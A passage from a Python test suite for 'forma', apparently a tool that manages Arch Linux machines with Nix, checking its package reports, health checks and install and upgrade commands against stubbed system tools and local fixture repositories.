            block.splitlines()[0].split()[0]: block.splitlines()[1:]
            for block in result.stdout.split("\n\n")[1:]
        }
        self.assertEqual([line.split()[0] for line in sections["Unmanaged"]], ["vim"])
        self.assertEqual(
            sorted(line.split()[0] for line in sections["Duplicates"]),
            ["fixture-app", "gh", "onlyoffice"],
        )

    def test_packages_prints_the_report_as_json(self):
        result = self.run_forma("packages", "--json", **self.packages_fixture())
        self.assertEqual(result.returncode, 0, result.stderr)
        report = json.loads(result.stdout)
        self.assertEqual(set(report), {"packages", "unmanaged", "duplicates"})
        self.assertEqual(
            [row["name"] for row in report["packages"]],
            sorted(row["name"] for row in report["packages"]),
        )
        rows = {row["name"]: row for row in report["packages"] if row["kind"] != "home"}
        self.assertEqual(
            rows["ripgrep"],
            {
                "name": "ripgrep",
                "native": "ripgrep",
                "manager": "pacman",
                "owner": "machine",
                "kind": "machine",
                "hold": False,
                "state": "missing",
            },
        )
        self.assertEqual(rows["zen-browser"]["manager"], "aur")
        self.assertEqual(rows["gh"]["state"], "in this home")
        self.assertEqual(rows["forma"]["native"], None)
        self.assertEqual(rows["linux"]["hold"], True)
        self.assertEqual(report["unmanaged"], ["vim"])
        self.assertEqual(
            sorted(entry["name"] for entry in report["duplicates"]),
            ["fixture-app", "gh", "onlyoffice"],
        )
        self.assertEqual(set(report["duplicates"][0]), {"name", "reason"})

    def test_packages_reads_the_fixture_manifest_and_home_generation(self):
        # The fixture machine's real manifest and home generation.
        manifest = INPUTS["manifest"]
        generation = INPUTS["generation"]
        profiles = self.home / ".local/state/nix/profiles"
        profiles.mkdir(parents=True)
        (profiles / "home-manager-1-link").symlink_to(generation)
        (profiles / "home-manager").symlink_to("home-manager-1-link")
        self.script(self.root / "bin/pacman", "exit 0")
        result = self.run_forma("packages", FAKE_EVAL=manifest)
        self.assertEqual(result.returncode, 0, result.stderr)
        # A name can have two rows, one of kind home.
        cells = table_cells(result.stdout)
        rows = {cell[0]: cell for cell in cells if cell[4] != "home"}
        home = {cell[0]: cell for cell in cells if cell[4] == "home"}
        for name in ("forma", "noctalia-config", "nix-output-monitor"):
            with self.subTest(name):
                self.assertEqual(rows[name][2], "Home Manager")
                self.assertEqual(rows[name][5], "in this home")

        # The platform installs the packages of a profile, not the home.
        self.assertEqual(rows["neovim"][1:3], ["neovim", "pacman"])
        self.assertEqual(rows["gh"][1:3], ["github-cli", "pacman"])
        for name in ("fzf", "git", "zsh"):
            with self.subTest(name):
                self.assertEqual(home[name][1:4], ["-", "Home Manager", "home-manager"])
                self.assertEqual(home[name][5], "in this home")

        self.assertNotIn("noctalia-config", home)
        self.assertEqual(rows["forma"][1], "-")
        # A Home Manager package keeps its Arch name for duplicate detection.
        self.assertEqual(rows["nix-output-monitor"][1], "nix-output-monitor")
        self.assertEqual(rows["sunshine"][2], "LizardByte")
        self.assertEqual(rows["zsh"][4:], ["required", "missing"])

    def test_checkhealth_reports_a_session_without_its_lock(self):
        bin_dir = self.root / "bin"
        self.script(bin_dir / "passwd", 'echo "fixture ${PASSWORD:-P} 2026-01-01"')
        self.script(
            bin_dir / "systemctl",
            '[[ $* == "--user show wayland-wm@"* ]] && echo "Hyprland $LOCK"',
        )
        entry = self.root / "etc/nix-config/session-start"
        entry.parent.mkdir(parents=True)
        entry.write_text("")
        skip = self.home / ".local/state/nix-config/session-lock-skip"

        def finding(**env: str) -> str:
            result = self.run_forma("checkhealth", FORMA_ROOT=str(self.root), **env)
            (line,) = (
                line
                for line in result.stdout.splitlines()
                if line.split()[1:2] == ["lock"]
            )

            return line

        self.assertTrue(finding(LOCK="--locked-cmd x").startswith("ok"))
        self.assertIn("this session started unlocked", finding(LOCK=""))
        self.assertIn("no password", finding(LOCK="--locked-cmd x", PASSWORD="L"))
        skip.parent.mkdir(parents=True, exist_ok=True)
        skip.write_text("")
        self.assertIn(str(skip), finding(LOCK="--locked-cmd x"))
        getty = self.root / "etc/systemd/system/getty@tty1.service.d"
        getty.mkdir(parents=True)
        (getty / "overrides.conf").write_text("[Service]\nUser=another\n")
        self.assertTrue(finding(LOCK="").startswith("ok"))

    def test_checkhealth_reports_a_keyring_that_stays_locked(self):
        bin_dir = self.root / "bin"
        self.script(
            bin_dir / "busctl",
            'case "$*" in *GetConnectionUnixProcessID*) echo "$OWNER" ;; '
            '*" Locked") echo "$LOCKED" ;; esac',
        )
        self.script(bin_dir / "ps", 'echo "$PROGRAM"')
        service = self.root / "etc/pam.d/passwd"
        service.parent.mkdir(parents=True)
        service.write_text("password optional pam_gnome_keyring.so\n")

        def finding(owner="u 12", locked="b false", program="gnome-keyring-d") -> str:
            result = self.run_forma(
                "checkhealth",
                FORMA_ROOT=str(self.root),
                OWNER=owner,
                LOCKED=locked,
                PROGRAM=program,
            )
            (line,) = (
                line
                for line in result.stdout.splitlines()
                if line.split()[1:2] == ["keyring"]
            )

            return line

        self.assertTrue(finding().startswith("ok"))
        self.assertTrue(finding(owner="").startswith("ok"))
        self.assertIn("is locked", finding(locked="b true"))
        self.assertIn("no login keyring", finding(locked=""))
        self.assertIn("keepassxc serves", finding(program="keepassxc"))

    def cifra_finding(self, status: int) -> str:
        """The line `keyring` while `cifra status` ends with this status."""
        self.script(
            self.root / "bin/cifra",
            f'[ "$*" = status ] && exit {status}; exit 99',
        )
        service = self.root / "etc/pam.d/passwd"
        service.parent.mkdir(parents=True, exist_ok=True)
        service.write_text(
            "password optional pam_exec.so /nix/store/x/bin/cifra add-password --pam\n"
        )
        result = self.run_forma("checkhealth", FORMA_ROOT=str(self.root))
        (line,) = (
            line
            for line in result.stdout.splitlines()
            if line.split()[1:2] == ["keyring"]
        )

        return line

    def test_checkhealth_reports_what_cifra_reports(self):
        socket = self.home / ".config/systemd/user/cifra.socket"
        socket.parent.mkdir(parents=True, exist_ok=True)
        socket.symlink_to("/nix/store/x/lib/systemd/user/cifra.socket")
        self.assertTrue(self.cifra_finding(0).startswith("ok"))
        for status in (6, 1):
            with self.subTest(status=status):
                line = self.cifra_finding(status)
                self.assertFalse(line.startswith("ok"), line)
                self.assertIn("cifra status", line)

    def test_checkhealth_leaves_cifra_to_the_account_that_has_it(self):
        self.assertTrue(self.cifra_finding(1).startswith("ok"))

    def test_checkhealth_reports_duplicate_managers(self):
        env = self.packages_fixture() | {"FORMA_ROOT": str(self.root)}
        result = self.run_forma("checkhealth", **env)
        self.assertEqual(result.returncode, 1)
        found = [
            line
            for line in result.stdout.splitlines()
            if line.split()[1:2] == ["packages"]
        ]
        self.assertEqual(len(found), 1, result.stdout)
        self.assertTrue(found[0].startswith("warn"))
        self.assertIn("gh", found[0])
        self.assertIn("pacman -Rns github-cli", found[0])
        self.assertIn("pacman -Rns fixture-app", found[0])
        self.assertIn("onlyoffice", found[0])
        self.assertIn("fixture-suite fixture-viewer", found[0])
        self.assertNotIn("pacman -Rns onlyoffice-bin", found[0])

    def checkout_lines(self, **env):
        """The checkhealth lines that need a value of the checkout, by label."""
        result = self.run_forma("checkhealth", FORMA_ROOT=str(self.root), **env)
        self.assertNotIn("Traceback", result.stderr)
        self.assertEqual(result.returncode, 1, result.stdout)

        return {
            line.split()[1]: line
            for line in result.stdout.splitlines()
            if line.split()[1] in ("packages", "patched", "mirrors", "aur")
        }

    def test_checkhealth_passes_its_values_to_noctalia_config(self):
        selection = {"home": "alice@fixture", "enabled": True}
        self.script(
            self.root / "bin/noctalia-config",
            f'printf "%s\\n" "$@" > {self.root / "noctalia-arguments"}',
        )
        self.checkout_lines(FAKE_NOCTALIA=json.dumps(selection))
        arguments = (self.root / "noctalia-arguments").read_text().splitlines()
        self.assertEqual(
            json.loads(arguments[arguments.index("--selection") + 1]), selection
        )

        # Without the account, noctalia-config has nothing to compare.
        (self.root / "noctalia-arguments").unlink()
        result = self.run_forma(
            "checkhealth", FORMA_ROOT=str(self.root), FAKE_NOCTALIA="null"
        )
        user = pwd.getpwuid(os.getuid()).pw_name
        self.assertIn(
            f"warn  noctalia  not checked: the checkout declares no account {user}\n",
            result.stdout,
        )
        self.assertFalse((self.root / "noctalia-arguments").exists())

    def test_checkhealth_keeps_the_checks_whose_value_evaluates(self):
        error = "error: fixture mirror failure"
        found = self.checkout_lines(FAKE_EVAL_ERROR=error, FAKE_EVAL_FAILS="c.mirrors")
        self.assertEqual(
            found["packages"], "ok    packages  no package has two managers"
        )
        self.assertEqual(
            found["patched"], "ok    patched   no patched package is declared"
        )
        self.assertEqual(
            found["mirrors"],
            f"warn  mirrors   cannot read the declared mirrors: {error}",
        )

    def test_checkhealth_names_a_shared_evaluation_failure_once(self):
        error = "error: fixture evaluation failure"
        found = self.checkout_lines(FAKE_EVAL_ERROR=error)
        self.assertEqual(
            found["packages"],
            f"warn  packages  cannot read the package manifest: {error}",
        )
        for label in ("patched", "mirrors", "aur"):
            self.assertEqual(
                found[label],
                f"warn  {label:<9} not checked: the checkout does not evaluate "
                "(see packages)",
            )

        evaluations = [call for call in self.recorded() if " eval " in f"{call} "]
        self.assertCountEqual(evaluations, set(evaluations))

    def test_checkhealth_shows_why_the_preferences_do_not_evaluate(self):
        error = "error: fixture home failure"
        self.script(self.root / "bin/noctalia-config", "exit 0")
        result = self.run_forma(
            "checkhealth",
            FORMA_ROOT=str(self.root),
            FAKE_EVAL_ERROR=error,
            FAKE_EVAL_FAILS="c.noctalia",
        )
        self.assertIn(
            f"warn  noctalia  cannot read the Noctalia preferences: {error}\n",
            result.stdout,
        )
        self.assertIn("ok    packages  no package has two managers", result.stdout)

    def test_checkhealth_passes_each_line_on_when_its_check_ends(self):
        gate = self.root / "gate"
        os.mkfifo(gate)
        self.script(self.root / "bin/noctalia-config", f"read -r _ < {gate}\nexit 4")
        with subprocess.Popen(
            [FORMA, "checkhealth"],
            env=self.env | {"FORMA_ROOT": str(self.root)},
            stdout=subprocess.PIPE,
            stderr=subprocess.DEVNULL,
        ) as process:
            assert process.stdout is not None
            try:
                ready, _, _ = select.select([process.stdout], [], [], 20)
                early = os.read(process.stdout.fileno(), 65536) if ready else b""
            finally:
                # Opened for both directions, the write does not wait for a reader.
                with gate.open("r+b", buffering=0) as release:
                    release.write(b"\n")
                    rest = process.stdout.read()

        self.assertIn(b" switch ", early)
        self.assertIn(b" noctalia ", rest)

    def test_checkhealth_reports_a_patched_package_that_differs(self):
        declared = self.root / "patched.json"
        declared.write_text(
            json.dumps(
                [
                    {
                        "name": "noctalia",
                        "version": "5.6.0-2.1",
                        "marker": "source-1",
                        "option": "fixture.patch",
                    }
                ]
            )
        )
        marker = self.root / "usr/share/noctalia/nix-config-source"
        marker.parent.mkdir(parents=True)
        status = self.root / "pacman-status"
        # Replaces the pacman of the package fixture.
        env = self.packages_fixture() | {
            "FORMA_ROOT": str(self.root),
            "FAKE_PATCHED": str(declared),
        }
        self.script(
            self.root / "bin/pacman",
            f'case "$*" in\n'
            f'  "-Q noctalia") sed -n 1p {status} ;;\n'
            f'  "-Sddp --print-format %v noctalia") sed -n 2p {status} ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        cases = (
            ("noctalia 5.6.0-2.1", "source-1", "5.6.0-2", None),
            ("noctalia 5.6.0-2", "", "5.6.0-2", "run forma upgrade system"),
            ("noctalia 5.6.0-2.1", "source-0", "5.6.0-2", "run forma upgrade system"),
            (
                "noctalia 5.6.0-2.1",
                "source-1",
                "5.6.0-3",
                "repository has 5.6.0-3, the patch follows 5.6.0-2; "
                "adopt a Forma that follows 5.6.0-3, or set fixture.patch = false",
            ),
            (
                "noctalia 5.6.0-2.1",
                "source-1",
                "5.5.0-1",
                "repository has the older 5.5.0-1, the patch follows 5.6.0-2; "
                "run forma upgrade system later",
            ),
        )
        for installed, source, repository, problem in cases:
            with self.subTest(
                installed=installed, source=source, repository=repository
            ):
                marker.write_text(source + "\n")
                status.write_text(f"{installed}\n{repository}\n")
                result = self.run_forma("checkhealth", **env)
                found = [
                    line
                    for line in result.stdout.splitlines()
                    if line.split()[1:2] == ["patched"]
                ]
                self.assertEqual(len(found), 1, result.stdout)
                if problem is None:
                    self.assertTrue(found[0].startswith("ok"), found[0])
                else:
                    self.assertTrue(found[0].startswith("warn"), found[0])
                    if repository == "5.5.0-1":
                        self.assertNotIn("adopt a Forma", found[0])

                    self.assertIn(problem, found[0])

    def test_checkhealth_names_an_unreachable_or_stale_mirror(self):
        now = int(time.time())
        roots = {}
        for name, lastsync in (
            ("missing", None),
            ("stale", str(now - 2 * 86400)),
            ("garbled", "x"),
            ("fresh", str(now)),
        ):
            root = self.root / "mirrors" / name
            if lastsync is not None:
                root.mkdir(parents=True)
                (root / "lastsync").write_text(lastsync + "\n")

            roots[name] = f"file://{root}"

        declared = self.root / "mirrors.json"
        env = {"FORMA_ROOT": str(self.root), "FAKE_MIRRORS": str(declared)}

        def mirror_lines(names):
            declared.write_text(
                json.dumps([f"{roots[name]}/$repo/os/$arch" for name in names])
            )
            result = self.run_forma("checkhealth", **env)
            self.assertNotIn("Traceback", result.stderr)

            return result, [
                line
                for line in result.stdout.splitlines()
                if line.split()[1:2] == ["mirrors"]
            ]

        result, found = mirror_lines(["missing", "stale", "garbled", "fresh"])
        self.assertEqual(result.returncode, 1)
        self.assertEqual(len(found), 1, result.stdout)
        self.assertTrue(found[0].startswith("warn  mirrors"), found[0])
        for name in ("missing", "stale", "garbled"):
            self.assertIn(roots[name], found[0])

        self.assertIn("2 days", found[0])
        self.assertNotIn(roots["fresh"], found[0])
        self.assertTrue(found[0].endswith("in arch.mirrors"), found[0])

        _, found = mirror_lines(["fresh"])
        self.assertEqual(len(found), 1)
        self.assertTrue(found[0].startswith("ok    mirrors"), found[0])

    def test_packages_reports_a_manifest_that_does_not_evaluate(self):
        env = self.packages_fixture() | {
            "FAKE_EVAL_ERROR": "error: fixture evaluation failure"
        }
        result = self.run_forma("packages", **env)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("error: fixture evaluation failure", result.stderr)
        self.assertEqual(result.stdout, "")

    def prepare_install(self, wheel="alice", mirrorlist=None):
        (self.flake / "configuration.nix").write_text("# shipped example\n")
        git = [
            "git",
            "-C",
            str(self.flake),
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
        ]
        subprocess.run([*git, "init", "-q"], check=True)
        subprocess.run([*git, "add", "."], check=True)
        subprocess.run([*git, "commit", "-qm", "fixture"], check=True)
        root = self.root / "machine"
        (root / "boot").mkdir(parents=True)
        (root / "etc").mkdir()
        (root / "etc/hostname").write_text("box\n")
        (root / "usr/share/i18n").mkdir(parents=True)
        (root / "usr/share/i18n/SUPPORTED").write_text(
            "en_US.UTF-8 UTF-8\nur_PK UTF-8\nsr_RS@latin UTF-8\nen_US ISO-8859-1\n"
            # A glibc name that the option type does not accept.
            "es_419.UTF-8 UTF-8\n"
        )
        if mirrorlist is not None:
            (root / "etc/pacman.d").mkdir()
            (root / "etc/pacman.d/mirrorlist").write_text(mirrorlist)

        for image in ("initramfs-linux.img", "initramfs-linux-fallback.img"):
            (root / "boot" / image).write_text("image")

        gpu = root / "sys/bus/pci/devices/0000:03:00.0"
        gpu.mkdir(parents=True)
        (gpu / "class").write_text("0x030000\n")
        (gpu / "vendor").write_text("0x1002\n")
        bin_dir = self.root / "bin"
        self.script(
            bin_dir / "getent",
            'case "$1 $2" in\n'
            '  "passwd alice") echo "alice:x:1000:1000:Alice A,,,:/home/alice:/bin/bash" ;;\n'
            f'  "group wheel") echo "wheel:x:998:{wheel}" ;;\n'
            "  *) exit 2 ;;\n"
            "esac",
        )
        self.script(bin_dir / "timedatectl", "echo Asia/Taipei")
        self.script(
            bin_dir / "lsinitcpio",
            '[[ "$1 $2 $3" == "--cpio --nocolor --verbose" ]] && '
            'printf "%s\\n" "-rwxr-xr-x 1 root root 10 Jan 1 1970 init"',
        )

        return {"FORMA_INSTALL_ROOT": str(root), "USER": "alice"}

    def test_install_writes_the_machine_then_plans_and_updates(self):
        valid = [f"https://m{n}.example.org/archlinux/$repo/os/$arch" for n in range(6)]
        env = self.prepare_install(
            mirrorlist="".join(
                [
                    "## Taiwan\n",
                    f"#Server = {valid[0].replace('m0', 'commented')}\n",
                    "Server = http://plain.example.org/$repo/os/$arch\n",
                    "Server = https://fixed.example.org/core/os/x86_64\n",
                    "Server = https://archive.archlinux.org/repos/2026/12/05/$repo/os/$arch\n",
                    "Server = https://umea.archive.pkgbuild.com/repos/2026/12/05/$repo/os/$arch\n",
                    *(f"Server = {url}\n" for url in valid),
                ]
            )
        )
        result = self.run_forma(
            "install", "--role", "minimal", "--snapshot", "2026-01-02", "--yes", **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        written = (self.flake / "configuration.nix").read_text()
        for expected in (
            'role = "minimal";',
            'arch.snapshot = "2026-01-02";',
            'networking.hostname.name = "box";',
            'time.timeZone = "Asia/Taipei";',
            "users.users.alice = {",
            'description = "Alice A";',
            'graphics = "amd";',
            'initramfs.images = [ "/boot/initramfs-linux.img" ];',
            "  arch.mirrors = [\n"
            + "".join(f'    "{url}"\n' for url in valid[:5])
            + "  ];\n",
        ):
            self.assertIn(expected, written)

        self.assertNotIn("@", written.replace("`forma install`", ""))
        self.assertEqual(
            [call for call in self.recorded() if call.startswith("deploy")],
            ["deploy --plan", "deploy --update"],
        )

    def test_install_into_an_empty_directory_creates_a_machine_flake(self):
        env = self.prepare_install()
        tag = "github:abnertu/forma/v0.9.0"
        for name, args, url in (
            ("tagged", ("--forma-input", tag), tag),
            ("default", (), "github:abnertu/forma"),
        ):
            with self.subTest(url=url):
                machine = self.root / name
                result = self.run_forma(
                    "--dir", str(machine), "install", "--yes", *args, **env
                )
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn(
                    f'inputs.forma.url = "{url}";', (machine / "flake.nix").read_text()
                )

        self.assertIn("forma.lib.mkFlake", (machine / "flake.nix").read_text())
        self.assertIn("users.users.alice", (machine / "configuration.nix").read_text())
        self.assertIn(
            "arch.mirrors = [ ];", (machine / "configuration.nix").read_text()
        )
        tracked = subprocess.run(
            ["git", "-C", str(machine), "ls-files"], capture_output=True, text=True
        ).stdout.split()
        self.assertEqual(sorted(tracked), ["configuration.nix", "flake.nix"])
        self.assertIn(f"{machine}#deployment", "\n".join(self.recorded()))

    def test_install_refuses_another_input_for_an_existing_flake(self):
        env = self.prepare_install()
        flake = self.flake / "flake.nix"
        flake.write_text('{ inputs.forma.url = "github:abnertu/forma/v0.9.0"; }\n')
        for tag, status in (("v0.9.1", 2), ("v0.9.0", 0)):
            with self.subTest(tag=tag):
                url = f"github:abnertu/forma/{tag}"
                result = self.run_forma(
                    "install", "--yes", "--force", "--forma-input", url, **env
                )
                self.assertEqual(result.returncode, status, result.stderr)
                self.assertEqual(bool(self.recorded()), status == 0)

    def test_install_without_yes_only_plans_when_not_interactive(self):
        env = self.prepare_install()
        self.assertEqual(self.run_forma("install", **env).returncode, 0)
        self.assertEqual(
            [call for call in self.recorded() if call.startswith("deploy")],
            ["deploy --plan"],
        )

    @staticmethod
    def lock(rev, ref=None):
        original = {"owner": "abnertu", "repo": "forma", "type": "github"}
        if ref:
            original["ref"] = ref

        nodes = {
            "root": {"inputs": {"forma": "forma"}},
            "forma": {"locked": {"rev": rev, "type": "github"}, "original": original},
        }

        return json.dumps({"nodes": nodes, "root": "root", "version": 7}) + "\n"

    def upgrade_machine(self, url, rev, ref=None, form="inputs.forma.url = {};"):
        """A machine flake whose forma input is `url`, locked at `rev`."""
        line = form.format(json.dumps(url))
        (self.flake / "flake.nix").write_text(
            '{\n  description = "machine";\n  ' + line + "\n  outputs = _: { };\n}\n"
        )
        (self.flake / "flake.lock").write_text(self.lock(rev, ref))

    def deploys(self):
        return [call.rstrip() for call in self.recorded() if call.startswith("deploy")]

    def updates(self):
        return [
            call for call in self.recorded() if " flake update forma " in call + " "
        ]

    def snapshot(self):
        return {
            name: (self.flake / name).read_bytes()
            for name in ("flake.nix", "flake.lock")
        }

    def test_upgrade_self_keeps_the_url_and_refreshes_its_lock(self):
        for url, ref, form in (
            ("github:abnertu/forma", None, "inputs.forma.url = {};"),
            (
                "github:abnertu/forma/v0.9.0",
                "v0.9.0",
                "inputs = {{ forma.url = {}; }};",
            ),
        ):
            with self.subTest(url=url):
                self.calls.unlink(missing_ok=True)
                self.upgrade_machine(url, "a" * 40, ref, form)
                before = (self.flake / "flake.nix").read_bytes()
                new_lock = self.root / "new.lock"
                new_lock.write_text(self.lock("b" * 40, ref))
                result = self.run_forma(
                    "upgrade", "self", "--yes", FAKE_LOCK=str(new_lock)
                )
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual((self.flake / "flake.nix").read_bytes(), before)
                self.assertEqual(len(self.updates()), 1)
                self.assertIn(f"--flake {self.flake}", self.updates()[0])
                self.assertIn("a" * 12, result.stderr)
                self.assertIn("b" * 12, result.stderr)
                self.assertEqual(self.deploys(), ["deploy --plan", "deploy"])

    def test_upgrade_self_without_yes_only_plans_when_not_interactive(self):
        self.upgrade_machine("github:abnertu/forma", "a" * 40)
        result = self.run_forma("upgrade", "self")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(len(self.updates()), 1)
        self.assertEqual(self.deploys(), ["deploy --plan"])

    def test_upgrade_self_restores_the_flake_on_failure(self):
        self.upgrade_machine("github:abnertu/forma", "a" * 40)
        before = self.snapshot()
        broken = self.root / "broken.lock"
        broken.write_text("partial")
        result = self.run_forma(
            "upgrade", "self", "--yes", FAKE_UPDATE_STATUS="1", FAKE_LOCK=str(broken)
        )
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(self.snapshot(), before)
        self.assertEqual(self.deploys(), [])

    def test_upgrade_self_refuses_before_changing_the_flake(self):
        for url, ref, form in (
            ("path:/src/forma", None, "inputs.forma.url = {};"),
            ("github:other/forma", None, "inputs.forma.url = {};"),
            ("github:abnertu/forma", None, "inputs.forma.url = {0}; forma.url = {0};"),
            ("github:abnertu/forma", "broken-lock", "inputs.forma.url = {};"),
        ):
            with self.subTest(url=url, form=form):
                self.upgrade_machine(url, "a" * 40, ref, form)
                if ref == "broken-lock":
                    (self.flake / "flake.lock").write_text("{ not json")

                before = self.snapshot()
                result = self.run_forma("upgrade", "self", "--yes")
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertEqual(self.snapshot(), before)
                self.assertEqual(self.updates(), [])
                self.assertEqual(self.deploys(), [])

    def test_upgrade_self_points_to_upgrade_system_for_missing_packages(self):
        self.upgrade_machine("github:abnertu/forma", "a" * 40)
        result = self.run_forma("upgrade", "self", "--yes", SWITCH_STATUS="3")
        self.assertEqual(result.returncode, 3)
        self.assertIn("forma upgrade system", result.stderr)

    # forma upgrade aur, against local Git repositories as the AUR.

    def aur_setup(self, declared, *, unsatisfied=(), installed=None):
        """Declare AUR packages {pkgname: held}; fake pacman refuses `unsatisfied`
        and reports the `installed` {pkgname: version}."""
        self.aur = self.root / "aur"
        (self.aur / "rpc/v5").mkdir(parents=True, exist_ok=True)
        self.aur_rpc = {}
        rows = [
            {
                "name": name,
                "native": name,
                "manager": "aur",
                "owner": "test",
                "kind": "default",
                "hold": held,
                "homes": [],
            }
            for name, held in declared.items()
        ]
        manifest = self.root / "manifest.json"
        manifest.write_text(json.dumps(rows))
        refused = " ".join(unsatisfied)
        versions = "".join(
            f"  {name}) echo '{name} {version}'; exit 0 ;;\n"
            for name, version in (installed or {}).items()
        )
        self.script(
            self.root / "bin/pacman",
            "if [[ $1 == -Q ]]; then\n  case $2 in\n"
            + versions
            + "  esac\n  exit 1\nfi\n"
            f'refused=" {refused} "\n'
            'for a; do [[ $refused == *" $a "* ]] && exit 1; done\nexit 0',
        )
        self.env = self.env | {
            "FAKE_EVAL": str(manifest),
            "FORMA_TEST_AUR": self.aur.as_uri(),
            "XDG_CACHE_HOME": str(self.root / "cache"),
        }

    def aur_commit(
        self,
        base,
        version,
        pkgnames=None,
        extra="",
        maintainer="alice",
        files=None,
        sections=None,
    ):
        """Commit a .SRCINFO and `files` {path: text or bytes} to the AUR repository of
        `base`; return the commit. `extra` goes to the base section of .SRCINFO,
        `sections` {pkgname: lines} to the pkgname sections."""
        repo = self.aur / f"{base}.git"
        git_env = os.environ | {
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@example.invalid",
        }
        if not repo.exists():
            subprocess.run(["git", "init", "-q", str(repo)], check=True)

        epoch, _, rest = version.rpartition(":")
        pkgver, pkgrel = rest.split("-")
        names = pkgnames or [base]
        text = f"pkgbase = {base}\n\tpkgver = {pkgver}\n\tpkgrel = {pkgrel}\n"
        text += f"\tepoch = {epoch}\n" if epoch else ""
        text += extra
        text += "".join(
            f"\npkgname = {name}\n{(sections or {}).get(name, '')}" for name in names
        )
        (repo / ".SRCINFO").write_text(text)
        for path, content in (files or {}).items():
            (repo / path).parent.mkdir(parents=True, exist_ok=True)
            if isinstance(content, bytes):
                (repo / path).write_bytes(content)
            else:
                (repo / path).write_text(content)

        subprocess.run(["git", "-C", str(repo), "add", "--all"], check=True)
        subprocess.run(
            ["git", "-C", str(repo), "commit", "-q", "-m", version],
            check=True,
            env=git_env,
        )
        for name in names:
            self.aur_rpc[name] = {
                "Name": name,
                "PackageBase": base,
                "Maintainer": maintainer,
                "Version": version,
            }

        self.write_rpc()

        return subprocess.run(
            ["git", "-C", str(repo), "rev-parse", "HEAD"],
            check=True,
            capture_output=True,
            text=True,
        ).stdout.strip()

    def write_rpc(self):
        (self.aur / "rpc/v5/info").write_text(
            json.dumps({"type": "multiinfo", "results": list(self.aur_rpc.values())})
        )

    def aur_lock(self, packages=None):
        path = self.flake / "aur.lock"
        if packages is not None:
            path.write_text(json.dumps({"version": 1, "packages": packages}))

        return json.loads(path.read_text())["packages"]

    def entry(self, base, commit, version, maintainer="alice"):
        return {
            "base": base,
            "commit": commit,
            "version": version,
            "maintainer": maintainer,
        }

    def test_upgrade_aur_moves_an_entry_to_head(self):
        self.aur_setup({"foo": False, "bar": False})
        old_foo = self.aur_commit("foo", "1.0-1")
        old_bar = self.aur_commit("bar", "2.0-1")
        self.aur_lock(
            {
                "foo": self.entry("foo", old_foo, "1.0-1"),
                "bar": self.entry("bar", old_bar, "2.0-1"),
            }
        )
        foo = self.aur_commit("foo", "1.1-1", maintainer="bob")
        bar = self.aur_commit("bar", "2.1-1")
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {
                "foo": self.entry("foo", foo, "1.1-1", "bob"),
                "bar": self.entry("bar", bar, "2.1-1"),
            },
        )
        self.assertIn(f"aur.lock: foo 1.0-1 -> 1.1-1 ({foo[:12]})", result.stderr)
        self.assertIn(f"aur.lock: bar 2.0-1 -> 2.1-1 ({bar[:12]})", result.stderr)
        self.assertNotIn(QUESTION, result.stderr)

    def test_upgrade_aur_keeps_a_held_entry(self):
        self.aur_setup({"foo": True})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1")
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", old, "1.0-1")})

    def test_upgrade_aur_locks_a_held_package_without_an_entry(self):
        self.aur_setup({"foo": True})
        head = self.aur_commit("foo", "1.0-1")
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", head, "1.0-1")})

    def test_upgrade_aur_drops_an_undeclared_entry(self):
        self.aur_setup({"foo": False})
        head = self.aur_commit("foo", "1.0-1")
        gone = self.entry("bar", "0" * 40, "1.0-1")
        self.aur_lock({"foo": self.entry("foo", head, "1.0-1"), "bar": gone})
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(set(self.aur_lock()), {"foo"})

    def test_upgrade_aur_locks_one_commit_for_each_base(self):
        self.aur_setup({"one": False, "two": False})
        head = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two", "three"])
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        lock = self.aur_lock()
        self.assertEqual(set(lock), {"one", "two"})
        self.assertEqual({entry["commit"] for entry in lock.values()}, {head})

    def test_upgrade_aur_keeps_a_base_whose_held_pkgname_stays(self):
        self.aur_setup({"one": True, "two": False})
        old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        locked = {
            "one": self.entry("pair", old, "1.0-1"),
            "two": self.entry("pair", old, "1.0-1"),
        }
        self.aur_lock(locked)
        self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn(
            "two kept: another pkgname of pair keeps its commit", result.stderr
        )
        self.assertNotIn("->", result.stderr)
        self.assertEqual(self.aur_lock(), locked)

    def test_upgrade_aur_adds_an_untracked_lock_to_git(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        subprocess.run(["git", "init", "-q", str(self.flake)], check=True)
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        result = self.run_forma("upgrade", "aur")
        self.assertEqual(result.returncode, 0, result.stderr)
        tracked = subprocess.run(
            ["git", "-C", str(self.flake), "ls-files", "--", "aur.lock"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertEqual(tracked.stdout, "aur.lock\n")

    def test_upgrade_aur_keeps_an_entry_that_the_aur_lacks(self):
        self.aur_setup({"foo": False, "gone": False})
